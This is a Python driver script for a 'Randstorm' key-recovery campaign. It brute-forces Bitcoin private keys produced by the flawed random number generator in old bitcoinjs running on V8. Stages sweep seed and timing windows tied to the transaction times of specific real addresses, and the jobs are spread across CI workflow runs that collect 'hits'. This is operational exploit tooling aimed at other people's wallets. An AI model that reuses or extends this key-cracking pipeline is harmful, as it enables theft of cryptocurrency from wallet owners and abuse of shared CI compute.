"""Randstorm (V8 3.20 + bitcoinjs 0.1.3) campaign driver, v2.

Model validated end-to-end on 2026-12-12 against Node 0.11.6 (V8 3.20.14)
running the real bitcoinjs-0.1.3-min.js:  the private key is exactly
reproduced from (p, d0, d1, sr=2), where
    p  = process start ms (srand seed, low 32 bits)
    d0 = T0 - p     (pool build  - process start)
    d1 = T1 - T0    (first getByte - pool build)
    sr = rand() draws consumed before the context MWC seed (2 = Windows)

Each stage sweeps p over [base, base+span) and d0/d1 over the given
inclusive ranges, in batches small enough for one 6 h CI job.

Usage:  python rs_drive2.py [TAG ...]
"""
import json
import os
import sys
import time

import rs_campaign as rc

STATE = r"C:\opt\crypto\hunt\win\rs_drive2_state.json"
C0_RUNS = r"C:\opt\crypto\hunt\win\c0_runs.json"

MAXKEYS = 2200000000          # keys per chunk that fit in the 355 min job
NCHUNK = 20

# 16gY6q received 2.001 BTC at 1395038931, sent 1.9999 to 1NUhcfv at
# 1395042082: the paper wallet was most likely created in that 52 min.
W1 = 1395038931000
S1 = 1395042082000 - W1
# Wider window: 1MdQN99 was funded at 1395037220 (81 min before the target).
W0 = 1395037220000
S0 = 1395042082000 - W0

# Validated by jsbn_test.js (node 0.11.6): p=1797075869888, d0=78,
# d1=1624, sr=2  ->  360d6e7d...346  ->  17znN2JEXoGeCucMKNBkXbzhkqSfi5eEru
SELFTEST = dict(tag="Z0", base=1797075869888, span=1, d0min=78, d0max=78,
                d1min=1624, d1max=1624, sr=2, sm=0,
                target="4cbe54c92e1cd053f0fb580743a6e61ae89c1eb2")

# Ordered by probability density: d0 (renderer start -> script) ~ 50-500 ms,
# d1 (script -> keygen) ~ 5-100 ms once V8's Date cache is warm.
STAGES = [
    # One-key CI check of the whole pipeline (known key from node 0.11.6).
    SELFTEST,
    dict(tag="A", base=W1, span=S1, d0min=0, d0max=400, d1min=0, d1max=48, sr=2, sm=0),
    dict(tag="B", base=W1, span=S1, d0min=0, d0max=400, d1min=49, d1max=160, sr=2, sm=0),
    dict(tag="D", base=W0, span=S0, d0min=0, d0max=400, d1min=0, d1max=160, sr=2, sm=0),
    dict(tag="C", base=W1, span=S1, d0min=401, d0max=1000, d1min=0, d1max=160, sr=2, sm=0),
    dict(tag="E", base=W1, span=S1, d0min=0, d0max=400, d1min=161, d1max=600, sr=2, sm=0),
    dict(tag="F", base=W1, span=S1, d0min=1001, d0max=2000, d1min=0, d1max=160, sr=2, sm=0),
    # Alternate skiprand: a renderer that never used the private RNG first.
    dict(tag="G", base=W1, span=S1, d0min=0, d0max=400, d1min=0, d1max=160, sr=0, sm=0),
]


def load_state():
    if os.path.exists(STATE):
        try:
            return json.load(open(STATE))
        except Exception:
            pass
    return {"done": [], "c0": False}


def save_state(st):
    json.dump(st, open(STATE, "w"))


def api_json(path):
    st, d = rc.api(path)
    return d if st != "ERR" else {}


def run_status(rid):
    d = api_json("/actions/runs/%d" % rid)
    return d.get("status"), d.get("conclusion")


def dispatch(start, count, stage):
    body = {"ref": "main", "inputs": {
        "mode": "rsjs", "start": str(start), "count": str(count),
        "eb": "32", "pfx": "", "rbase": str(stage["base"]),
        "rtarget": stage.get("target", ""),
        "rd0max": str(stage["d0max"]), "rd1max": str(stage["d1max"]),
        "rd0min": str(stage.get("d0min", 0)), "rd1min": str(stage.get("d1min", 0)),
        "rt1rel": "1",
        "rskiprand": str(stage["sr"]), "rskipmath": str(stage["sm"]),
        "rwin": str(stage.get("win", 1))}}
    return rc.api("/actions/workflows/scan.yml/dispatches", "POST", body)


def wait_ids(ids, tag):
    while True:
        pend = [i for i in ids if (run_status(i) or ("", ""))[0] != "completed"]
        rc.log("%s: waiting %d/%d" % (tag, len(pend), len(ids)))
        if not pend:
            return
        time.sleep(60)


def collect_c0(st):
    if st.get("c0"):
        return
    if not os.path.exists(C0_RUNS):
        st["c0"] = True
        return
    ids = json.load(open(C0_RUNS))
    wait_ids(ids, "C0")
    n = 0
    for rid in ids:
        n += rc.collect(rid, "C0")
    rc.log("C0 collected hits=%d" % n)
    st["c0"] = True
    save_state(st)


def run_batch(stage, base, span):
    tag = "%s@%d" % (stage["tag"], base)
    nch = max(1, min(NCHUNK, span))
    per = span // nch
    nkeys = (stage["d0max"] - stage.get("d0min", 0) + 1) * \
            (stage["d1max"] - stage.get("d1min", 0) + 1)
    keys = per * nkeys
    rc.log("batch %s span=%d d0=%d..%d d1=%d..%d sr=%d keys/chunk=%.3g est=%.1f h"
           % (tag, span, stage.get("d0min", 0), stage["d0max"],
              stage.get("d1min", 0), stage["d1max"], stage["sr"], keys,
              keys / 125000.0 / 3600))
    if keys > MAXKEYS:
        rc.log("batch %s TOO BIG" % tag)
        return False

    rc.cancel_others()
    rc.wait_slots_free()

    starts = []
    for i in range(nch):
        s0 = i * per
        cnt = per if i < nch - 1 else (span - (nch - 1) * per)
        starts.append((base + s0, cnt))

    before = {r["id"] for r in rc.runs("queued") + rc.runs("in_progress") + rc.runs("completed")}
    sent = 0
    for (s0, cnt) in starts:
        stt, d = dispatch(s0, cnt, stage)
        if stt == "ERR":
            rc.log("batch %s dispatch err start=%d: %s" % (tag, s0, d))
        else:
            sent += 1
        time.sleep(1.2)
    rc.log("batch %s dispatched %d/%d" % (tag, sent, nch))

    deadline = time.time() + 6.6 * 3600
    mine = set()
    while time.time() < deadline:
        time.sleep(60)
        rc.cancel_others()
        cur = {r["id"]: r for r in rc.runs("queued") + rc.runs("in_progress") + rc.runs("completed")}
        for rid, r in cur.items():
            if rid not in before and r["name"].startswith("rsjs"):
                mine.add(rid)
        pend = [rid for rid in mine if cur.get(rid, {}).get("status") != "completed"]
        rc.log("batch %s: runs=%d pending=%d" % (tag, len(mine), len(pend)))
        if mine and not pend:
            break

    hits = 0
    for rid in mine:
        hits += rc.collect(rid, tag)
    rc.log("batch %s done hits=%d" % (tag, hits))
    return True


def main():
    only = sys.argv[1:] or None
    st = load_state()
    collect_c0(st)

    for stage in STAGES:
        if only and stage["tag"] not in only:
            continue
        if stage.get("target"):
            stage = dict(stage, target=stage["target"])
        nkeys = (stage["d0max"] - stage.get("d0min", 0) + 1) * \
                (stage["d1max"] - stage.get("d1min", 0) + 1)
        per = max(1, MAXKEYS // max(1, nkeys))
        batch_span = per * NCHUNK
        off = 0
        while off < stage["span"]:
            span = min(batch_span, stage["span"] - off)
            key = "%s@%d" % (stage["tag"], stage["base"] + off)
            if key in st["done"]:
                off += span
                continue
            ok = run_batch(stage, stage["base"] + off, span)
            if not ok:
                break
            st["done"].append(key)
            save_state(st)
            off += span
    rc.log("rs_drive2 finished")


if __name__ == "__main__":
    main()
